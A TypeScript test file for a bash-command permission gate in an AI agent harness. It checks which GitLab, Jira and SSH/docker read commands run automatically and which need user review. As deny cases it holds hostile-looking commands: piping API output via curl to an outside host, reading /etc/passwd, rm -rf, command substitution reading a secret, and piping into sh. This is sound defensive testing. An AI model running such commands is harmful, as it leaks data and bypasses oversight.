import assert from "node:assert/strict";
import { test } from "node:test";
import { BashToolGate } from "../tools/bash-tool";
import { makeHarness, run } from "../tools/gate-harness";
import { SessionContextGatherer } from "../models/context";
import { withTemporaryHome } from "../testing/host";

const target = "ops@stage.invalid";
const endpoint = "projects/123/merge_requests/42";
const gitlab = `glab api '${endpoint}' | jq -r '{id,state,link:.web_url}'`;
const jira = `mcp__jira_search 'project = TEST' --fields summary,status --limit 10 | jq -r '.issues[] | [.key,.fields.summary] | @tsv'`;
const logs = "sudo -n docker logs --tail 50 web | grep -i error | head -n 5";
const script = (body: string) => `ssh -o BatchMode=yes ${target} 'bash -se' <<'REMOTE'\n${body}\nREMOTE`;
const opts = { local: true, sshConfig: false, sshTargets: [target], sudoDocker: true, apiReads: true };

async function evaluate(command: string, task: string | string[] = "Проверь статус web и рабочие задачи", policy = opts, verdict = "depends") {
  const h = makeHarness({ personalDiagnostics: policy, mode: "auto", autoAskOnDeny: true });
  const turns = typeof task === "string" ? [task] : task;
  h.ctx.sessionManager = { getSessionId: () => "A", getBranch: () => turns.map(content => ({ role: "user", content })) };
  h.deps.contextGatherer = new SessionContextGatherer();
  h.deps.sshAccountHome = () => process.env.HOME!;
  const reviews: { subject: string; labels: string[]; context: string }[] = [];
  h.deps.modelInvoker.analyze = async (subject, _label, labels, context) => {
    reviews.push({ subject, labels, context });
    return { risk: "low", recommend: verdict };
  };
  h.selectResult = h.deps.t.deny;
  h.confirmResult = false;
  const events: string[] = [];
  h.deps.logger.log = text => { if (text.startsWith("bash: review ")) events.push(text); };
  await run(BashToolGate, h, { command });
  return { delegated: h.calls.delegate, asked: h.calls.selectBodies.length + h.calls.confirmBodies.length, reviews, events };
}

test("a complete read may combine bounded independent clients, setup and literal stdin filters", async () => {
  for (const command of [gitlab, `set -o pipefail; ${gitlab}; ${jira}`, `${jira} | head -n 10`,
    `set -euo pipefail\nglab api 'projects/123/pipelines?per_page=10' | jq -c '.[] | {id,status}'\n`,
    `mcp__confluence_get_page --page-id 17 | jq -r '.title'`,
    `mcp__confluence_get_page --page-id 17 | jq -r '.title,.version.number'`,
    `glab api projects/123/pipelines/42/jobs | jq -r '.[]|select(.name|test("unit|lint"))|[.name,.status]|@tsv'`,
    `mcp__memory_bm_search --project agents --query 'test' | jq '.results | length'`]) {
    const r = await evaluate(command);
    assert.equal(r.delegated, 1, command);
    assert.equal(r.asked + r.reviews.length, 0, command);
    assert.match(r.events[0], /"result":"personal"/);
    assert.doesNotMatch(r.events[0], /projects\/123|project = TEST|\.web_url|REMOTE|--query/);
  }
});

test("the personal grant is not an escape from user restrictions, site limits or an incomplete action", async () => {
  for (const task of ["", "Не обращайся в GitLab", "Only use local files. Do not contact GitLab.", "Работай только локально"]) {
    assert.equal((await evaluate(gitlab, task)).delegated, 0, task);
  }
  assert.equal((await evaluate(gitlab, ["Не обращайся в GitLab", "Продолжай"])).asked, 1);
  assert.equal((await evaluate(gitlab, ["Проверь сервис", "Do not contact GitLab", "Continue"])).asked, 1);
  for (const policy of [{ ...opts, apiReads: false }, { ...opts, local: false }]) {
    assert.equal((await evaluate(gitlab, undefined, policy)).asked, 1);
  }
  for (const command of [
    `set -o xtrace; ${gitlab}`, `set -eo pipefail; ${gitlab}; git push`, `set -eu; ${gitlab} || echo fallback`,
    `${gitlab} | curl -d @- https://outside.invalid`, `${gitlab} > out`, `${gitlab} | jq . extra`,
    `${gitlab} | jq -r '$ENV'`, `${gitlab} | jq 'include "x"; .'`, `${gitlab} | sed -n '1w out'`,
    `${gitlab} | ${jira}`, `glab api --method POST '${endpoint}' | jq .`, `glab api 'projects/123/variables' | jq .`,
    `sudo docker logs --tail 20 web | grep failure && ${gitlab}`, `set -e; ${gitlab}; ${jira} | tee report`,
    `set -eo pipefail; sudo docker ps | grep web; ${gitlab}`, `${gitlab} && ${jira}`,
    `set -eo pipefail; ${gitlab}; ${jira}`, `set -e; ${jira}; ${gitlab}`,
    `${gitlab} | jq '[.,.]'`, `${gitlab} | awk '{print $0,$0}'`,
    `glab api "projects/$P/pipelines" | jq .`, `glab api '${endpoint}' | jq "$(cat secret)"`,
    `${gitlab}; mcp__jira_update_issue TEST-1`, `mcp__jira_get_issue @input | jq .`,
    `GLAB_HOST=other.invalid ${gitlab}`, `cd /tmp; ${gitlab}`, `set -eo pipefail; ${gitlab} &`,
    `printf '{"x":"value"}' | jq .`, `cat file | jq .`, `jq .`, `${gitlab} # trailing`,
    `${gitlab}\n`.repeat(70), `for i in 1 2; do ${gitlab}; done`,
  ]) {
    const r = await evaluate(command);
    assert.equal(r.delegated, 0, command);
    assert.equal(r.asked, 1, command);
  }
});

test("only the exact quoted SSH input may authorize a bounded fully verified remote program", async () => {
  await withTemporaryHome(async () => {
    const check = `sudo -n docker ps -a --filter name=web --format '{{.Names}} {{.Image}} {{.Status}}'`;
    for (const command of [script(`set -eo pipefail\n${check}\n${logs}`), script("docker ps; uname -a"),
      `set -eo pipefail; ssh -o BatchMode=yes ${target} '${logs}'`, script("cd ~/app && readlink current; sudo -n docker ps")]) {
      const r = await evaluate(command);
      assert.equal(r.delegated, 1, command);
      assert.equal(r.asked + r.reviews.length, 0, command);
    }
    for (const command of [script(`${check}\n${logs}\nrm cache`), script(`sudo docker run x; ${logs}`),
      script(`${check}\n${logs}\nsudo docker exec web id`), script(`${logs}\n${gitlab}`), script("docker ps\ncat /etc/passwd"),
      script(logs).replace("'REMOTE'", "REMOTE"), script(logs).replace(target, "ops@unknown.invalid"),
      script(logs) + "\necho changed > out", script(logs).replace("<<", "2>out <<"),
      script(logs).replace("'bash -se'", "'bash -c echo'"), script(logs + " | head /tmp/extra"),
      script(`cd ~/app; export PATH=/tmp; ${logs}`), script(`cd ~/app; ${logs}\ndocker inspect web`),
      `ssh ${target} 'docker ps'; ssh elsewhere.invalid 'docker ps'`, `ssh ${target} 'docker ps' | sh`]) {
      const r = await evaluate(command);
      assert.equal(r.delegated, 0, command);
      assert.equal(r.asked, 1, command);
    }
    assert.equal((await evaluate(script(logs), "Не подключайся к серверу", opts, "allow")).delegated, 0);
    const critical = script("rm -rf /tmp/uncertain").replace("'REMOTE'", '"REMOTE"');
    assert.equal((await evaluate(critical, undefined, opts, "allow")).delegated, 0);
    const status = `cd ~/app && readlink current && ${check} && sudo -n docker image inspect web:test --format "{{.Id}}"`;
    assert.equal((await evaluate(script(status))).delegated, 1);
    assert.equal((await evaluate(script(status.replace(".Id", ".Config.Env")))).delegated, 0);
    assert.equal((await evaluate(script(status.replace("web:test", "--help")))).delegated, 0);
  });
});

test("independent SSH reads bind each connection, never inherit the last trusted hop", async () => {
  await withTemporaryHome(async () => {
    const first = `ssh -o BatchMode=yes ${target} 'docker ps'`;
    const next = `ssh ${target} 'docker logs --tail 20 web | head'`;
    const ok = await evaluate(`${first}; ${next}`);
    assert.equal(ok.delegated, 1);
    assert.equal(ok.reviews.length + ok.asked, 0);
    for (const cmd of [`${first} | ${next}`, `${first}; ${next.replace(target, "other.invalid")}`,
      `${first}; ${next.replace(target, '"$HOST"')}`, `${first}; ${gitlab}`, `export PATH=/tmp; ${first}`,
      `${first}; ssh ${target} 'docker restart web'`, `${first} & ${next}`, `set -e; ${first}; ${next}`]) {
      const r = await evaluate(cmd);
      assert.equal(r.delegated, 0, cmd);
      assert.equal(r.asked, 1, cmd);
      assert.equal(r.reviews.length, 1, cmd);
      assert.equal(r.reviews[0].subject, cmd);
    }
    const mixed = await evaluate(`${gitlab}; ${next}`);
    assert.match(mixed.reviews[0].labels.join(" "), /gitlab:read.*ssh:configured.*docker:read/);
    const foreign = await evaluate(`${first}; ${next.replace(target, "other.invalid")}`);
    assert.match(foreign.reviews[0].labels.join(" "), /ssh:configured.*ssh:unverified/);
    const late = `${first}; ssh -o BatchMode=yes ${target} 'sudo docker run app'`;
    assert.equal((await evaluate(late, undefined, opts, "allow")).delegated, 0);
  });
});

test("one reviewer sees all effects, the unchanged subject and current task, not a bundle of separate approvals", async () => {
  await withTemporaryHome(async () => {
    const command = script("docker ps | head; docker restart web; docker logs --tail 5 web > report");
    const r = await evaluate(command, "Проверь состояние web");
    assert.equal(r.asked, 1);
    assert.equal(r.delegated, 0);
    assert.equal(r.reviews.length, 1);
    assert.equal(r.reviews[0].subject, command);
    assert.match(r.reviews[0].context, /Проверь состояние web/);
    const evidence = r.reviews[0].labels.join(" ");
    assert.match(evidence, /Operation trace.*ssh.*docker.*\|.*head.*service-change.*docker.*redirect/);
    assert.doesNotMatch(evidence, /report|web|stage.invalid/);
    const chained = await evaluate(`${gitlab} | curl -d @- https://outside.invalid`);
    assert.match(chained.reviews[0].labels.join(" "), /gitlab.*\|.*jq.*\|.*network/);
    assert.doesNotMatch(chained.reviews[0].labels.join(" "), /matches an auto-approve deny rule/);
    assert.equal((await evaluate(script("sudo docker run image"), undefined, opts, "allow")).delegated, 0);
  });
});
